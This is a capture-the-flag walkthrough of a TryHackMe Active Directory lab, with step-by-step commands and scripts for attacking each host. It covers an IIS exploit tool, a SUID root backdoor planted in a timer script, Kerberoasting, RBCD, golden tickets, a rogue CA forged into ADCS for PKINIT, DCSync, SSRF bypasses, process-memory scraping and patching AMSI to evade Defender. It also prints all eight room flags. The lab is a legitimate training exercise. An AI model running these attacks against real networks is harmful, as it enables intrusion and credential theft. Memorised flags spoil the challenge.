---
title: "TryHackMe SQ10 Mt. Ransummit: ADCS PKINIT to the Vault"
date: 2026-12-27T20:42:00+05:30
lastmod: 2026-12-27T20:42:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-sq10/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Side Quest
  - active directory
  - adcs
  - pki
  - pkinit
  - kerberos
  - dcsync
  - shamir secret sharing
  - ssrf
  - windows privilege escalation

draft: false
description: "SQ10 Mt. Ransummit walkthrough: abuse ADCS PKI writes to forge a rogue CA, pass PKINIT as the DC, recover three Shamir shares, and unlock the Summit vault."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
| SQ10: The Scaling of Mt. Ransummit | ![SQ10: The Scaling of Mt. Ransummit room icon](https://cdn-images.tryhackme.com/room-icons/6228f0d4ca8e57005149c3e3-1796378225964) |

SQ10 is the full-network finale of the 2026 Side Quest. [Mt. Ransummit: Shamir Secret Sharing Unlock](/post/thm-room-mt-ransummit-unlock/) was the door; this room is the mountain behind it. The climb starts with an IIS web shell and ends inside Summit's vault, with eight flags across two Active Directory forests and the Summit segment. If you have not done [SQ9 CAN-mas](/post/thm-room-sq9-dashing-through-the-canmas/) yet, its web-to-root ladder is good practice for the first half.

Eight flags, one climb:

- STREAM-WEB: IIS remote code execution.
- STREAM-BROKER: unauthenticated message queue leak.
- CREEK-GW: root through a writable maintenance timer.
- CREEK-FS: Kerberoast and RBCD.
- DC-CREEK: Backup Operators and backup-intent SMB.
- DC-CYPHER: child golden ticket with an ExtraSid across the forest trust.
- SUMMIT-DC: ADCS PKI object writes, a rogue CA, and PKINIT as the DC machine account.
- SUMMIT-WALLET: three Shamir shares and a vault unlock.

## Stage 1: STREAM-WEB and the IIS web shell

STREAM-WEB (`192.168.140.10`) runs IIS 10 with an ASP.NET application vulnerable to NemesIIS (CVE-2026-142748). Check the target, then use the WinSxS path that matches this build:

```bash
python3 NemesIIS-CVE-2026-142748-EN.py check --target http://192.168.140.10/
python3 NemesIIS-CVE-2026-142748-EN.py exec \
  --target http://192.168.140.10/ \
  --winsxs amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602 \
  --no-fallback --read-retries 2 --cmd whoami
```

The x86 NetFx path also works as a fallback. Run one request at a time: the reader uses fixed `%TEMP%\o` and `%TEMP%\e` files, so overlapping requests can leave one locked and return HTTP 500 even when the command ran.

Execution starts as `iis apppool\cyphercreekstream`. Read the application flag:

```text
C:\inetpub\CypherCreekStream\App_Data\flag.txt
THM{th3_str34ms_publ1c_f4c3_7cb4a743}
```

Flag 1 is **`THM{th3_str34ms_publ1c_f4c3_7cb4a743}`**.

## Stage 2: The broker queue and the gateway timer

The stream broker at `192.168.140.11:8808` exposes unauthenticated queue peeking:

```bash
curl -sS 'http://192.168.140.11:8808/api/peek?queue=broker.identity'
curl -sS 'http://192.168.140.11:8808/api/peek?queue=gw.provision'
```

The `broker.identity` queue holds the relay marker for the broker host itself: **`THM{m1dn1ght_d4ta_bus_br0ker_e5f80679}`** (flag 2).

The `gw.provision` queue leaks the current SSH deployment key for `svc-databus` targeting `192.168.140.20`. The AttackBox cannot reach `.20` directly, so stage the recovered key on STREAM-WEB through a temporary HTTP listener and open SSH from the IIS host:

```powershell
powershell -NoProfile -Command "(New-Object Net.WebClient).DownloadFile('http://10.10.100.2:8899/gw.key','C:\Windows\Temp\gw.key')"
ssh.exe -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=C:\Windows\Temp\kh -i C:\Windows\Temp\gw.key svc-databus@192.168.140.20
```

On the gateway, the maintenance timer runs as root every two minutes:

```bash
systemctl list-timers --all | grep databus-maint
systemctl cat databus-maint
ls -l /opt/databus/bin/spool-maint.sh
```

The service runs `/opt/databus/bin/spool-maint.sh`, which is group-writable by `svc-databus`. The trap is an early `exit 0`: anything appended to the end of the file never executes. Insert a SUID Bash copy before the first `exit 0`:

```python
from pathlib import Path

path = Path('/opt/databus/bin/spool-maint.sh')
script = path.read_text()
payload = """cp /bin/bash /tmp/.rbsh
chown root:root /tmp/.rbsh
chmod 4755 /tmp/.rbsh"""

if payload not in script:
    marker = 'exit 0'
    if marker in script:
        script = script.replace(marker, payload + '\n' + marker, 1)
    else:
        script = script.rstrip() + '\n' + payload + '\n'
    path.write_text(script)
```

After the next timer tick:

```bash
/tmp/.rbsh -p -c 'id'
/tmp/.rbsh -p -c 'cat /root/flag.txt'
```

That is root, and the gateway flag is **`THM{d4ta_bus_t1m3r_r00t_246601b9}`** (flag 3).

The gateway has Python 3 but no pip or Impacket. Download a wheelhouse on the AttackBox (`impacket`, `ldap3`, `pyasn1`, `ldapdomaindump`, `dnspython`, `pycryptodomex`, `charset-normalizer`), copy it to `.20`, and unpack each wheel with Python's `zipfile`. The example scripts land under `/home/svc-databus/imp-local/impacket-0.13.1.data/scripts/`:

```bash
export PYTHONPATH=/home/svc-databus/imp-local
IMP=/home/svc-databus/imp-local/impacket-0.13.1.data/scripts
```

## Stage 3: Kerberoast and RBCD on CREEK-FS

The gateway's `/etc/sssd/sssd.conf` contains an LDAP bind account (`svc-sssd`) that can read the child domain. Kerberoasting finds `HTTP/creek-fs.creek.cypher.local` on `svc-bkpexec`; crack the TGS with hashcat mode `13100`.

The useful ACE is on the CREEK-FS computer object, `CN=CREEK-FS,CN=Computers,DC=creek,DC=cypher,DC=local`: `svc-bkpexec` has `ReadControl`, `WriteProperties`, and `Self` (`0x20028`). That is enough to write `msDS-AllowedToActOnBehalfOfOtherIdentity` and run an RBCD attack:

```bash
python3 "$IMP/rbcd.py" -action write -delegate-from svc-bkpexec \
  -delegate-to 'CREEK-FS$' -dc-ip 192.168.140.30 \
  'CREEK.CYPHER.LOCAL/svc-bkpexec:<svc-bkpexec-password>'
python3 "$IMP/getST.py" -spn 'cifs/creek-fs.creek.cypher.local' \
  -impersonate Administrator -dc-ip 192.168.140.30 \
  'CREEK.CYPHER.LOCAL/svc-bkpexec:<svc-bkpexec-password>'
export KRB5CCNAME="$PWD/Administrator@cifs_creek-fs.creek.cypher.local@CREEK.CYPHER.LOCAL.ccache"
python3 "$IMP/smbclient.py" -k -no-pass -target-ip 192.168.140.25 \
  CREEK.CYPHER.LOCAL/Administrator@creek-fs.creek.cypher.local
```

At the SMB prompt, open `C$`, change to `Users\Administrator\Desktop`, and read `flag.txt` and `NOTICE.txt`. Flag 4 is **`THM{rbcd_s4u_creek_fs_e9c100ed}`**. The notice identifies Cypher Creek's directory services as being under Summit Capital Partners interim administration, which is the breadcrumb to the parent side of the trust.

## Stage 4: Backup Operators and the child DC

With the CREEK-FS Administrator ticket, dump the local SAM and LSA secrets from `.25`. The output contains the CREEK-FS machine account secret, and `CREEK-FS$` is a member of Backup Operators in the child domain. Get a TGT for the machine account:

```bash
python3 "$IMP/getTGT.py" -hashes :"$CREEKFS_NT_HASH" -dc-ip 192.168.140.30 \
  'CREEK.CYPHER.LOCAL/CREEK-FS$'
export KRB5CCNAME="$HOME/CREEK-FS$.ccache"
```

A normal SMB read of the DC-CREEK Administrator profile is denied. Backup Operators can open the file with the backup-intent flag, `FILE_OPEN_FOR_BACKUP_INTENT` (`0x4000`). Impacket's Python SMB API makes this clean:

```python
from impacket.smbconnection import SMBConnection
from impacket.smb3structs import (
    FILE_READ_DATA, FILE_OPEN_FOR_BACKUP_INTENT,
    FILE_NON_DIRECTORY_FILE, FILE_OPEN, SMB2_IL_IMPERSONATION,
)

smb = SMBConnection('DC-CREEK.creek.cypher.local', '192.168.140.30', timeout=15)
smb.kerberosLogin('CREEK-FS$', '', 'CREEK.CYPHER.LOCAL', useCache=True)
tree = smb.connectTree('C$')
for path in (r'Users\Administrator\Desktop\flag.txt',
             r'Users\Administrator\Desktop\NOTICE.txt'):
    handle = smb.openFile(
        tree, path,
        desiredAccess=FILE_READ_DATA,
        shareMode=7,
        creationOption=FILE_OPEN_FOR_BACKUP_INTENT | FILE_NON_DIRECTORY_FILE,
        creationDisposition=FILE_OPEN,
        fileAttributes=0,
        impersonationLevel=SMB2_IL_IMPERSONATION,
    )
    print(smb.readFile(tree, handle, 0, 4096, singleCall=True).decode(errors='replace'))
    smb.closeFile(tree, handle)
smb.logoff()
```

Flag 5 is **`THM{ch1ld_ntds_dump_cr33k_dc_6f7b43e4}`**.

Reading the profile is only the first payoff. To get domain credentials, use the same Backup Operators access to copy the live registry hives through Remote Registry:

```bash
python3 "$IMP/reg.py" -hashes "$CREEKFS_LM_HASH:$CREEKFS_NT_HASH" \
  'CREEK/CREEK-FS$@192.168.140.30' backup \
  -o '\\DC-CREEK\C$\Windows\Temp'
```

The command writes `SYSTEM.save`, `SAM.save`, and `SECURITY.save` into `C:\Windows\Temp` on `.30`. Read them back with the backup-intent SMB open above, then parse locally:

```bash
python3 "$IMP/secretsdump.py" -system SYSTEM -sam SAM -security SECURITY LOCAL
python3 "$IMP/secretsdump.py" -hashes :"$DC_CREEK_NT_HASH" \
  -just-dc-user krbtgt -dc-ip 192.168.140.30 \
  'CREEK.CYPHER.LOCAL/DC-CREEK$@DC-CREEK.creek.cypher.local'
```

An early attempt to parse the live hives directly failed. Saving them through Remote Registry and reading the copies with backup intent was the path that worked. The DCSync output includes the child `krbtgt` AES256 key used for the trust ticket in the next stage.

{{< ad >}}

## Stage 5: An ExtraSid across the forest trust to DC-CYPHER

Use the child `krbtgt` AES256 key to forge a child golden ticket. The trick is the ExtraSid: add the parent domain's Enterprise Admins RID (`519`) so the child ticket carries parent-forest authorization when it crosses the trust.

```bash
ticketer.py -aesKey "$CREEK_KRBTGT_AES256" \
  -domain CREEK.CYPHER.LOCAL -domain-sid "$CREEK_DOMAIN_SID" \
  -user-id 500 -extra-sid "$PARENT_ENTERPRISE_ADMINS_SID" Administrator
export KRB5CCNAME="$PWD/Administrator.ccache"
proxychains4 getST.py -k -no-pass -spn krbtgt/CYPHER.LOCAL \
  -dc-ip 192.168.140.30 'CREEK.CYPHER.LOCAL/Administrator'
```

That saves `Administrator@krbtgt_CYPHER.LOCAL@CREEK.CYPHER.LOCAL.ccache`. Use the parent referral to request a CIFS ticket for the parent domain controller:

```python
import os
from impacket.krb5.ccache import CCache
from impacket.krb5.kerberosv5 import getKerberosTGS
from impacket.krb5.types import Principal
from impacket.krb5 import constants

referral = CCache.loadFile(os.environ['KRB5CCNAME'])
cred = referral.getCredential('krbtgt/CYPHER.LOCAL@CREEK.CYPHER.LOCAL')
request = cred.toTGS()
spn = Principal('cifs/dc-cypher.cypher.local',
                type=constants.PrincipalNameType.NT_SRV_INST.value)
tgs, cipher, old_key, new_key = getKerberosTGS(
    spn, 'CYPHER.LOCAL', '192.168.140.31',
    request['KDC_REP'], request['cipher'], request['sessionKey'])
parent = CCache()
parent.fromTGS(tgs, old_key, new_key)
parent.saveFile('parent-cifs.ccache')
```

Then read the flag with the CIFS cache:

```python
import io
from impacket.smbconnection import SMBConnection

smb = SMBConnection('dc-cypher.cypher.local', '192.168.140.31', timeout=15)
smb.kerberosLogin('Administrator', '', 'CREEK.CYPHER.LOCAL', useCache=True)
buf = io.BytesIO()
smb.getFile('C$', r'\Users\Administrator\Desktop\flag.txt', buf.write)
print(buf.getvalue().decode('utf-8', 'replace'))
smb.logoff()
```

Flag 6 is **`THM{3xtras1ds_1ntr4_f0r3st_eebcfb59}`**.

Two details cost time here. Pass the client realm `CREEK.CYPHER.LOCAL` in `kerberosLogin` even though the CIFS service ticket is for `CYPHER.LOCAL`; the ccache client realm is the child. The `smbclient.py` CLI replay stopped at `STATUS_MORE_PROCESSING_REQUIRED` with a valid ticket in this setup, while the Python API above worked.

The parent Kerberoast hashes, Server-Admins group, and the older SCCM and migration ACL leads were checked before this route. None produced a working credential or a live member server. Parent LDAP and DNS did reveal the trust to `RANSOMMIT.SUMMIT` and resolved `summit-dc.ransommit.summit` to `192.168.140.40`. A plain parent-trust referral could read Summit SYSVOL and NETLOGON, but `C$` denied access, so the next identity had to come from Summit's own PKI.

## Stage 6: The Summit PKI bridge and the DC machine certificate

Parent-domain DCSync recovers the `CYPHER\svc-pkibridge` account material. That account is not a domain administrator in Summit, but it has inherited `WriteProperty` on the Summit `CN=Public Key Services` subtree:

- `CN=NTAuthCertificates`
- the trusted root CA object under `CN=Certification Authorities`
- `CN=Ransommit-Summit-RootCA,CN=AIA`
- `CN=Ransommit-Summit-RootCA,CN=SUMMIT-DC,CN=CDP`
- the CA, KRA, and OID objects

This is not a template ESC1. The enrollable templates (`User`, `ClientAuth`, `EFS`, `UserSignature`) do not have `EnrolleeSuppliesSubject`, and the subject-supplying templates are admin-only. The path is an ACL on the PKI container itself: write a certificate you control into the trust stores the KDC uses.

We forged a cross-trust referral ticket for `svc-pkibridge`, requested an LDAP service ticket for `summit-dc.ransommit.summit`, and bound with Kerberos. Two libkrb5 settings matter: `SASL_NOCANON` and an `LDAPRC` with `SASL_NOCANON on`, otherwise the client canonicalizes the LDAP server to the wrong hostname.

```bash
export KRB5_CONFIG=/root/sq10/krb5.conf
export KRB5CCNAME=/root/sq10/summit_ldap.ccache
printf 'SASL_NOCANON on\n' > /tmp/ldaprc
LDAPRC=/tmp/ldaprc LDAPCONF=/tmp/ldaprc SASL_NOCANON=1 \
  proxychains4 ldapmodify -Y GSSAPI -H ldap://summit-dc.ransommit.summit -f publish_pki.ldif
```

Generate a self-signed CA with `CA:TRUE`, `keyCertSign`, and `cRLSign`, then publish its certificate to `NTAuthCertificates`, the trusted-root object, and the AIA object. Publish a signed CRL to the CDP object's `deltaRevocationList` and serve the same CRL through `certificateRevocationList`. Back up the original `certificateRevocationList` first; the original is a 966-byte CRL while the rogue CRL is smaller, so it is easy to distinguish.

Some of the Summit domain controllers cache their trust stores. After the DC refreshes, request a PKINIT TGT with a leaf certificate for Summit Administrator:

```bash
certipy auth -pfx admin_leaf3.pfx -password '<pfx-password>' \
  -username Administrator -domain ransommit.summit -dc-ip 192.168.140.40
```

The error changes from `KDC_ERROR_CLIENT_NOT_TRUSTED` to `KDC_ERR_KEY_EXPIRED`. That change is the proof the rogue CA is trusted: the KDC accepted the certificate chain and moved on to the account's password state. Summit's maximum password age is 42 days, and Administrator's password is 47 days old, so the KDC will not issue a TGT for that account.

Switch to the `SUMMIT-DC$` machine account. A first attempt with a certificate carrying the right SID and DNS name still returned `KDC_ERROR_CLIENT_NOT_TRUSTED`. The missing piece was the Domain Controller identity extension. Matching the existing DC certificate format fixed PKINIT:

- Subject `CN=SUMMIT-DC.ransommit.summit`.
- Template extension `1.3.6.1.4.1.311.20.2` with the UTF-16 value `DomainController`.
- Extended Key Usage: Client Authentication and Server Authentication.
- Key Usage: Digital Signature and Key Encipherment.
- SAN othername `1.3.6.1.4.1.311.25.1` containing a DER OCTET STRING of the DC object's 16-byte objectGUID, plus DNS SAN `SUMMIT-DC.ransommit.summit`.
- Security extension `1.3.6.1.4.1.311.25.2` containing the DC SID.
- CRL Distribution Point and AIA pointing at the Summit LDAP CDP/AIA objects.

With that certificate, PKINIT succeeds:

```bash
certipy auth -pfx summit_dc.pfx -password '<pfx-password>' \
  -username 'SUMMIT-DC$' -domain ransommit.summit -dc-ip 192.168.140.40
```

The output shows `Got TGT` and UnPAC-the-hash returns the `SUMMIT-DC$` NT hash. A domain controller machine account can perform DCSync, so use its ccache to read the Summit `krbtgt` and Administrator secrets:

```bash
export KRB5CCNAME=/root/sq10/pki/certs/summit-dc.ccache
proxychains4 secretsdump.py -k -no-pass -dc-ip 192.168.140.40 \
  -just-dc-user krbtgt 'ransommit.summit/SUMMIT-DC$@SUMMIT-DC.ransommit.summit'
proxychains4 secretsdump.py -k -no-pass -dc-ip 192.168.140.40 \
  -just-dc-user Administrator 'ransommit.summit/SUMMIT-DC$@SUMMIT-DC.ransommit.summit'
```

Forge a Summit golden ticket for Administrator, request a CIFS ticket for `SUMMIT-DC`, and read the desktop flag:

```bash
SID='S-1-5-21-2772739451-1431876384-4162683627'
ticketer.py -aesKey "$SUMMIT_KRBTGT_AES256" -domain RANSOMMIT.SUMMIT \
  -domain-sid "$SID" -user-id 500 Administrator
export KRB5CCNAME="$PWD/Administrator.ccache"
proxychains4 getST.py -k -no-pass -spn 'cifs/SUMMIT-DC.ransommit.summit' \
  -dc-ip 192.168.140.40 'RANSOMMIT.SUMMIT/Administrator'
```

Flag 7 is **`THM{adcffs_r0gue_c4_summ1t_ecfa01a7}`**.

Clean up the PKI after use: restore the original `certificateRevocationList` from the backup, delete the rogue CA value from the three `cACertificate` attributes, and delete the rogue CRL from `deltaRevocationList`. Leaving a rogue CA in `NTAuthCertificates` is a persistent domain-wide authentication backdoor.

## Stage 7: The Summit vault, three Shamir shares, and the wallet unlock

With Summit Domain Admin, `SUMMIT-DC` can reach the final segment. A Kerberos CIFS session gives SYSTEM on `.40` with PsExec:

```bash
proxychains4 psexec.py -k -no-pass -dc-ip 192.168.140.40 \
  -target-ip 192.168.140.40 \
  'RANSOMMIT.SUMMIT/Administrator@SUMMIT-DC.ransommit.summit' \
  'cmd.exe /c whoami'
```

That returns `nt authority\system`. To keep the attack host in control of the Summit segment, upload a small SOCKS server to `C:\Windows\Temp\csocks.exe`, stop the DNS service on `.40`, start the SOCKS listener on TCP 53, and add a third SOCKS hop through `192.168.140.40:53`. The hosts on the segment are:

- `.41` Summit Vault / Keystone KMS
- `.42` Summit Sign
- `.43` Summit SQL
- `.44` Summit Registry
- `.45` Summit Ops
- `.46` Summit Wallet

The room memo describes a 3-of-5 Shamir split over GF(256) using the AES polynomial `0x11b`. Only three shares are needed. We used shares 1, 2, and 3.

### Share 1: the Keystone KMS custody mirror

The KMS on `.41:8080` exposes an unauthenticated URL fetch endpoint at `/kms/v1/custody/mirror?target=...`. The `target` parameter accepts `file://`, so the first request leaks the service source:

```bash
curl -sS -G 'http://192.168.140.41:8080/kms/v1/custody/mirror' \
  --data-urlencode 'target=file:///opt/keystone/kmsd.py'
```

The internal custody node listens on `127.0.0.1:9900`. Its gate compares the raw last path segment to `shard-vault-01` case-sensitively, then URL-decodes and lowercases it before lookup. A case-changed path passes the gate and resolves to the sealed shard:

```bash
curl -sS -G 'http://192.168.140.41:8080/kms/v1/custody/mirror' \
  --data-urlencode 'target=http://127.0.0.1:9900/custody/v1/shard/SHARD-VAULT-01'
```

The returned value is a 32-hex share. The percent-encoded form `shard-vault-0%31` works too. The same KMS leaks a maintenance credential for Summit Sign:

```bash
curl -sS 'http://192.168.140.41:8080/kms/v1/secrets/signd-maint-credentials'
```

That credential is the `signer.lane` SSH password for `.42`.

### Share 2: Summit Sign process memory

Connect to `192.168.140.42` as `signer.lane`. The `signd.service` process keeps `SUMMIT_SHARD2:<32-hex>` only in memory; there is no file to read. The sudoers entry lets `signer.lane` run `journalctl -u signd*` with the `SETENV` tag. That is enough to choose a pager:

```sh
#!/bin/sh
/usr/bin/python3 /tmp/sq10_dump.py
exit 0
```

The helper locates the process whose command line contains `signd.py`, walks its readable mappings in `/proc/<pid>/maps`, and searches each range in `/proc/<pid>/mem`:

```python
import os, re

pid = None
for p in os.listdir('/proc'):
    if not p.isdigit():
        continue
    try:
        if b'signd.py' in open(f'/proc/{p}/cmdline', 'rb').read():
            pid = int(p)
            break
    except OSError:
        pass

if pid is None:
    raise SystemExit('signd.py not found')

for line in open(f'/proc/{pid}/maps'):
    span, perms, *_ = line.split()
    if 'r' not in perms:
        continue
    lo, hi = (int(x, 16) for x in span.split('-'))
    if hi - lo > 256 * 1024 * 1024:
        continue
    try:
        with open(f'/proc/{pid}/mem', 'rb', buffering=0) as mem:
            mem.seek(lo)
            data = mem.read(hi - lo)
    except OSError:
        continue
    match = re.search(rb'SUMMIT_SHARD2:([0-9a-fA-F]{32})', data)
    if match:
        print('SHARD2=' + match.group(1).decode())
        break
else:
    raise SystemExit('SUMMIT_SHARD2 marker not found')
```

Run it through the allowed sudo command:

```bash
sudo SYSTEMD_PAGERSECURE=0 SYSTEMD_PAGER=/tmp/sq10_pager.sh \
  /usr/bin/journalctl -u signd.service
```

The helper runs as root and prints `SHARD2=<32-hex>`. This is share 2. The annoying operational gotcha is the TTY: `journalctl` only invokes the pager when its output is a terminal. Over non-interactive SSH it dumped the journal and never ran the helper. `ssh -tt` (or an interactive Plink session) fixed it.

### Share 3: Summit SQL escrow

Kerberoast `svc_sqlsummit` (`MSSQLSvc/summit-sql.ransommit.summit`) and crack the TGS with hashcat mode `13100`. The password is refused for SQL password authentication, but Kerberos integrated authentication works and the account is SQL `sysadmin`:

```bash
export KRB5CCNAME=/root/sq10/sqlkrb/svc_sqlsummit.ccache
proxychains4 mssqlclient.py -k -no-pass -db master \
  -dc-ip 192.168.140.40 -target-ip 192.168.140.43 \
  'RANSOMMIT.SUMMIT/svc_sqlsummit@summit-sql.ransommit.summit'
```

`xp_cmdshell 'whoami /priv'` shows `SeImpersonatePrivilege`, but `xp_cmdshell` cannot read `C:\Users\blizzard.bear\Desktop\Blizzard Bear\keyescrow.bak`. The backup is the escrow source. Use an in-memory GodPotato/SigmaPotato helper to get SYSTEM:

- Stock helper binaries are blocked by Defender.
- A plain base64 helper is quarantined as soon as PowerShell reads it. XOR-obfuscate the bytes and write the loader with cmd `echo`, not PowerShell, so script AMSI does not flag the loader creation.
- On .NET Framework 4.8, `Assembly.Load(byte[])` is scanned by AMSI and throws `BadImageFormatException` with HRESULT `0x800700E1`. Patching `AmsiScanBuffer` in the current PowerShell process so it writes `AMSI_RESULT_CLEAN` and returns `S_OK` lets the helper load. The SigmaPotato assembly is x86, so run the loader under `C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe`.

Once the helper has a SYSTEM token, run a batch file that copies the escrow backup into the SQL service account's temp directory and grants it read access:

```bat
copy /y "C:\Users\blizzard.bear\Desktop\Blizzard Bear\keyescrow.bak" "C:\Users\svc_sqlsummit\AppData\Local\Temp\keyescrow.bak"
icacls "C:\Users\svc_sqlsummit\AppData\Local\Temp\keyescrow.bak" /grant "RANSOMMIT\svc_sqlsummit:R"
```

Restore the backup:

```sql
RESTORE FILELISTONLY FROM DISK = 'C:\Users\svc_sqlsummit\AppData\Local\Temp\keyescrow.bak';
RESTORE VERIFYONLY FROM DISK = 'C:\Users\svc_sqlsummit\AppData\Local\Temp\keyescrow.bak';
RESTORE DATABASE [SQ10_KeyEscrowRestore]
FROM DISK = 'C:\Users\svc_sqlsummit\AppData\Local\Temp\keyescrow.bak'
WITH MOVE 'KeyEscrow' TO 'C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\DATA\SQ10_KeyEscrowRestore.mdf',
MOVE 'KeyEscrow_log' TO 'C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\DATA\SQ10_KeyEscrowRestore_log.ldf', RECOVERY;
```

`FILELISTONLY` shows the logical names `KeyEscrow` and `KeyEscrow_log`. After the restore, open a connection with `ShardDB` as the current database. Read the KEK from the restored database and use it as the password for the symmetric key that protects row 3 of `ShardDB.dbo.KeyShards`:

```sql
DECLARE @k varchar(100) = (
  SELECT kek FROM [SQ10_KeyEscrowRestore].dbo.CustodyKEK WHERE name = 'SummitShardKey'
);
DECLARE @q nvarchar(max) =
  N'OPEN SYMMETRIC KEY SummitShardKey DECRYPTION BY PASSWORD = ''' +
  REPLACE(@k, '''', '''''') +
  N'''; SELECT CONVERT(varchar(max), DECRYPTBYKEY(Payload), 2) AS PlainHex ' +
  N'FROM ShardDB.dbo.KeyShards WHERE ShardId = 3; ' +
  N'CLOSE SYMMETRIC KEY SummitShardKey;';
EXEC sp_executesql @q;
```

`PlainHex` is the hex encoding of the UTF-16LE bytes of the share. Decode it with `bytes.fromhex(value).decode('utf-16le')` to get share 3.

The room also hides a share on `.44` Summit Registry and another on `.45` Summit Ops. The `.44` and `.45` paths use silver tickets built from historical `kvno 2` service-account keys recovered from an IFM copy of `ntds.dit` and its `supplementalCredentials` history. They are not required for the 3-of-5 threshold.

### Reconstructing the key and unlocking the wallet

Interpolate the three shares at `x = 0` over GF(256) with the AES reduction polynomial `0x11b`. Replace the placeholders with the three recovered 32-hex shares:

```python
def mul(a, b):
    out = 0
    for _ in range(8):
        if b & 1:
            out ^= a
        hi = a & 0x80
        a = (a << 1) & 0xff
        if hi:
            a ^= 0x1b
        b >>= 1
    return out

def power(a, n):
    out = 1
    while n:
        if n & 1:
            out = mul(out, a)
        a = mul(a, a)
        n >>= 1
    return out

shares = [
    (1, bytes.fromhex('<share-1>')),
    (2, bytes.fromhex('<share-2>')),
    (3, bytes.fromhex('<share-3>')),
]
secret = bytearray(16)
for j, (xj, value) in enumerate(shares):
    coeff = 1
    for m, (xm, _) in enumerate(shares):
        if m != j:
            coeff = mul(coeff, mul(xm, power(xj ^ xm, 254)))
    for i, byte in enumerate(value):
        secret[i] ^= mul(byte, coeff)
print(secret.hex())
```

The result is a 32-character lowercase hex master key. The Wallet on `192.168.140.46:8080` is source-restricted: `.42` can reach it, while `.40` cannot. From the Summit Sign SSH session, submit the key:

```bash
printf '{"key":"<reconstructed-key>"}' | \
  curl -sS -X POST 'http://192.168.140.46:8080/unlock' \
    -H 'Content-Type: application/json' --data-binary @-
```

The response is:

```json
{"ok": true, "flag": "THM{the_summit_is_yours_3c78b591}"}
```

Flag 8 is **`THM{the_summit_is_yours_3c78b591}`**.

## What the room teaches

- Directory write access is authentication access. A template ESC check will miss an ACL that lets a service account write certificates and CRLs into the PKI container. Write access to `NTAuthCertificates`, the trusted-root object, CDP, or AIA lets an attacker mint a certificate the KDC will accept. The details matter too: a DC machine certificate needs the objectGUID othername and the right DC template shape, not just a DNS name and a SID. Audit those attributes like you audit `Domain Admins`.
- A threshold scheme is only as strong as the independence of its share sources. A 3-of-5 split over GF(256) is mathematically sound, but one compromised identity could reach three shares through an SSRF in the KMS, a sudo pager rule that exposes process memory, and SQL escrow protected only by a service account's file ACL. Separate the custody endpoints, keep secrets out of long-lived process memory, and treat every SeImpersonate-capable service account as a SYSTEM boundary.

Room solved 100%: 1 task, 8 answers.
